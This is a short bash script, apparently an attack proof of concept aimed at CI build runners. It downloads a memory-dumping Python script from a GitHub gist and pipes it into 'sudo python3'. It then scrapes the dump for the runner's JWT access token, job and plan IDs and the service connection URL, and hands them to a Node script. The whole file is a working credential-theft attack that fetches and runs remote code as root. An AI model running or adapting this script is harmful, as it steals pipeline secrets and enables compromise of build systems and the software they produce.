#!/bin/bash
curl https://gist.githubusercontent.com/madder-g/d3f2f180c7ed4925de58e5f32d2a00a8/raw/4acb4f0a93250c9665d31371b4dceb3ecd0d4345/memdump.py | sudo python3 > output
export ACCESS_TOKEN=$(strings output | grep -i accesstoken | grep '{"Data":{"token":"' | head -n1 | grep -Eo 'eyJ.*"' | cut -d'"' -f1)
export JOB_ID=$(strings output | grep -Eo '"jobid":".{36}"' | cut -d '"' -f4)
export PLAN_ID=$(strings output | grep -Eo '"planid":".{36}"' | cut -d '"' -f4)
export RUN_SERVICE_URL=$(strings output | grep -Eo '"name":"systemvssconnection","url":"https://.*/"' | cut -d '"' -f8)
node script.js
